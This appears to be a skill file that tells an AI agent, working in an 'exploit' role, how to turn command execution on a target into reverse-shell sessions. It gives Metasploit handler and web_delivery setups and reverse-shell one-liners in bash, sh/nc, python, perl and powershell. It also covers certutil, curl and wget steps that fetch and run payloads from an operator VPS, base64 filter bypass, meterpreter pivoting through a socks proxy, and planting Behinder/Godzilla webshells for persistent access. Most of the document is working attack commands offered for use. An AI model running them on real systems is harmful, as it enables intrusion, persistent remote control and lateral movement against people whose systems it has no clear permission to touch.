---
name: shell-handler
description: Reverse shells and payload delivery: start an MSF/nc/socat listener on the VPS to catch a shell, or have the target pull a payload and drop it
whenToUse: When RCE/command execution needs a callback, follow-on payloads must be delivered, or one-shot command execution has to become an interactive session
role: exploit
enabled: true
---

# Reverse shells and payload delivery (getting a callback session)

> **Load the VPS config first**: every `$REDTEAM_VPS_HOST` / `$VPS_USER` in this skill comes from local config,
> written to `$DSH_HOME/.env` the first time by `bash $DSH_HOME/redteam/setup.sh`. Source it before each command:
> ```bash
> set -a; . "$DSH_HOME/.env" 2>/dev/null || . "$HOME/.dsh/.env"; set +a
> VPS_USER="${REDTEAM_VPS_USER:-ubuntu}"; VPS="$REDTEAM_VPS_HOST"
> ```
> If it was never configured, run `setup.sh` once (skill `redteam-setup`); it also verifies SSH connectivity and the payload service.

**Command execution is not a session.** A one-shot `?cmd=whoami` only proves there is a hole; it cannot be operated
continuously. This skill turns "can execute commands" into a **stable, interactive, reusable** callback session and
delivers follow-on payloads (shells, tunnels, scanners).

## Local infrastructure

| Item | Value |
| --- | --- |
| VPS | `$REDTEAM_VPS_HOST` (SSH port 22, private key `$DSH_HOME/redteam/toolkit/vps/id_rsa`) |
| Payload distribution | `http://$REDTEAM_VPS_HOST:9100/` (fscan/gogo/Behinder shell/Godzilla shell already synced) |
| Listener port range | `9000-9999` |
| Session management | `tmux` (a listener must run inside tmux, or it dies with the connection) |
| Local tools | `nc`, `socat`, `msfconsole` 6.5.3 (`exploit/multi/handler`, `exploit/multi/script/web_delivery` verified present) |

Companion skills: `vps-reverse-shell` (the concrete VPS login and listener operations), `webshell-toolkit` (dropping a Behinder/Godzilla shell).

## 1. Choosing: which one when

| Scenario | Use |
| --- | --- |
| **Temporary verification** (run one command and read the output) | `nc -lvnp <port>` + a bash/python callback on the target; leave once it is enough |
| **Long-running work / file transfer / tunneling** (**primary**) | **MSF `multi/handler`** (auto-reconnect, upgradable to meterpreter, can open socks) |
| **Target can only egress HTTP(S)** | `web_delivery` (MSF generates a one-liner the target runs to pull the payload) |
| **Windows target, must be stable** | MSF handler + `shell_to_meterpreter` upgrade |
| **Internal-network traffic must be proxied back** | after the shell, do **not** proxy through the shell — drop a WebShell → `suo5-tunnel` (see that skill) |

## 2. MSF handler (recommended primary)

```bash
# 1) start the listener inside tmux on the VPS (local or VPS, depending on callback direction)
tmux new -s handler
msfconsole -q

msf6 > use exploit/multi/handler
msf6 > set payload linux/x64/meterpreter/reverse_tcp   # Windows: windows/x64/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9001
msf6 > set ExitOnSession false      # key: keep waiting for reconnects when a session drops
msf6 > exploit -j                    # run the listener in the background
```

**Confirm the port is free before listening**: `ss -lntp | grep 9001`; the VPS security group must allow that port.

A full one-shot deliver-and-catch chain:
```bash
# target side (assuming a command execution point)
bash -c 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1'
# no bash? use another one-liner (see the table below)
```

## 3. One-liner callbacks per language (pick by target environment)

```bash
# Linux - bash
bash -i >& /dev/tcp/<IP>/<PORT> 0>&1
# Linux - no bash (sh + nc)
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc <IP> <PORT> > /tmp/f
# Linux - python3
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("<IP>",<PORT>));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call(["/bin/sh","-i"])'
# Linux - perl
perl -e 'use Socket;$i="<IP>";$p=<PORT>;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'
# Windows - powershell (watch the escaping and execution policy)
powershell -nop -w hidden -c "$c=New-Object Net.Sockets.TCPClient('<IP>',<PORT>);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([Text.Encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}"
# Windows - download a payload with certutil, then run it
certutil -urlcache -split -f http://$REDTEAM_VPS_HOST:9100/fscan.exe C:\Windows\Temp\f.exe && C:\Windows\Temp\f.exe -h 10.0.0.0/24
# Linux - download a payload with curl/wget
curl -s http://$REDTEAM_VPS_HOST:9100/gogo -o /tmp/gogo && chmod +x /tmp/gogo && /tmp/gogo -i 10.0.0.0/24 -m ss
```

**Encoding bypass**: when spaces/quotes are filtered, base64-encode and decode on the target:
```bash
# generate (locally)
echo -n 'bash -i >& /dev/tcp/$REDTEAM_VPS_HOST/9001 0>&1' | base64 -w0
# run on the target
echo <BASE64> | base64 -d | bash
```

## 4. MSF web_delivery (when only HTTP egress is possible)

```bash
msf6 > use exploit/multi/script/web_delivery
msf6 > set target 7              # 7 = Linux Python (run show targets for the list)
msf6 > set payload python/meterpreter/reverse_tcp
msf6 > set LHOST $REDTEAM_VPS_HOST
msf6 > set LPORT 9002
msf6 > exploit -j
# MSF prints a one-liner (roughly python -c "import urllib.request;...");
# feed it to the target's command execution point → the target pulls the payload → the session lands
```

## 5. Upgrading and keeping it

```bash
# upgrade the shell to meterpreter (opens socks, transfers files, escalates)
msf6 > sessions -l
msf6 > sessions -u <id>            # or use post/multi/manage/shell_to_meterpreter

# open an internal socks proxy through meterpreter
meterpreter > run autoroute -s 10.0.0.0/24
meterpreter > background
msf6 > use auxiliary/server/socks_proxy
msf6 > set SRVPORT 1080
msf6 > set VERSION 5
msf6 > exploit -j
# afterwards point proxychains at 127.0.0.1:1080 to work the internal network
```
> ⚠️ Accounting rule: **a proxy that only runs on your own VPS is not a tunnel**. Internal targets reached through
> meterpreter autoroute count as `entry_kind=target-agent` (forwarded by an already-controlled process on the target);
> `tunnel_add` must state the target-side end explicitly.

## 6. Discipline (mandatory)

1. **A listener must run inside tmux**: an SSH disconnect kills it and the session is lost. `tmux new -s handler` / `tmux a -t handler`.
2. **Check the port for occupancy first** and allow it in the VPS security group; do not open too many listeners on one machine at once (work through the 9000-9999 range in order).
3. **A reverse shell is the target dialing out**: when the target's egress is restricted, try HTTP(S) egress first (80/443/8080); if there is no egress at all, the only route is WebShell + tunnel (`suo5-tunnel`).
4. **Do not run payloads on production systems that restart services**; for privilege escalation / kernel exploits, assess restart risk first.
5. **Sessions must be recorded**: right after getting a shell, `session_check`, then it can be used later; for tunnels see `tunnel_add`.

## 7. Output and recording (mandatory)

1. **Record a callback session the moment it lands**: `access_add` (`method=reverse-shell`), with `evidence` stating "asset | shell type and privilege" (e.g. `10.0.0.5 | root shell (uid=0)`).
2. **Record the session**: `access_add` (`method=reverse-shell`, filling in `target`, `user`, `privilege`, the listener address and port).
3. **Record the tunnel** (if it is used to enter the internal network): `tunnel_add`, and `entry_kind` must state the target-side end
   (`target-outbound` = target calls back / runs the frp client, `target-http` = suo5 through the target's WebShell, `target-agent` = forwarded by an already-controlled process on the target),
   then `session_check` measures connectivity.
4. `chain_add` every key action: `stage_code=internet` (getting privilege from the internet side) / `boundary` (building the tunnel) / `internal`,
   with `tool` holding **the literal command** (including the full reverse-shell command or MSF config) and `result` an output digest (e.g. `uid=0(root) gid=0(root)`).
5. **Hand over an entry point the user can reuse**: prefer dropping a **Behinder/Godzilla shell** (skill `webshell-toolkit`) — the user can connect straight from the console;
   for a temporary reverse-shell session, state plainly that it is a one-shot session and not a deliverable entry point.
